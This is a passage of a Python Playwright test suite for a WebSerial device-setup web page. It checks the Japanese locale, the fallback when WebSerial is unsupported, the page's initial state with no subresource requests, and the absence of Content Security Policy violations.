    await check('R19 frame-buster', frame())

    async def ja():
        async with Harness(b, locale='ja-JP') as h:
            h.plug('p1', Rogue())
            await h.open()
            m = await h.connect()
            assert m == 'tvrogue に接続しました。', m
            assert await h.page.evaluate('document.documentElement.lang') == 'ja'
            return m
    await check('R20 Japanese locale', ja())

    async def unsupported():
        ctx = await b.new_context()
        await ctx.route('**/*', lambda r: r.fulfill(body=(REPO / 'web/index.html').read_bytes(), content_type='text/html')
                        if r.request.url == PAGE_URL else r.abort())
        p = await ctx.new_page()
        await p.goto(PAGE_URL)
        native = await p.evaluate("'serial' in navigator")
        await p.evaluate("1")
        cls = await p.evaluate('document.documentElement.className')
        vis = await p.is_visible('.unsupported')
        await ctx.close()
        return f"headless shell without the fake: 'serial' in navigator = {native}; html class={cls!r}; unsupported note visible={vis}"
    await check('R21 no WebSerial (info)', unsupported())

    async def initial():
        async with Harness(b) as h:
            await h.open()
            offs = [await h.off(s) for s in ['#s-name', '#s-wifi', '#s-ts', '#s-done']]
            assert all(offs) and not await h.off('#s-connect')
            assert await h.text('#connect') == 'Connect'
            assert h.requests == [PAGE_URL], h.requests
            return 'only step 1 active; the page loads nothing but itself'
    await check('R22 initial state, no subresource requests', initial())


async def main():
    async with async_playwright() as p:
        b = await p.chromium.launch()
        print(f'chromium {b.version}', flush=True)
        csp = []
        for fn in CASES:
            if FILTER and FILTER not in fn.__name__:
                continue
            await fn(b)
        await b.close()
    if not FILTER:
        record('R23 CSP: no violation or console CSP error in any case above', not CSP_SEEN, '; '.join(CSP_SEEN) or 'none seen')
    fails = [r for r in RESULTS if r[1] == 'FAIL']
    print(f'\n{len(RESULTS) - len(fails)} passed, {len(fails)} failed')
    return 1 if fails else 0


if __name__ == '__main__':
    sys.exit(asyncio.run(main()))
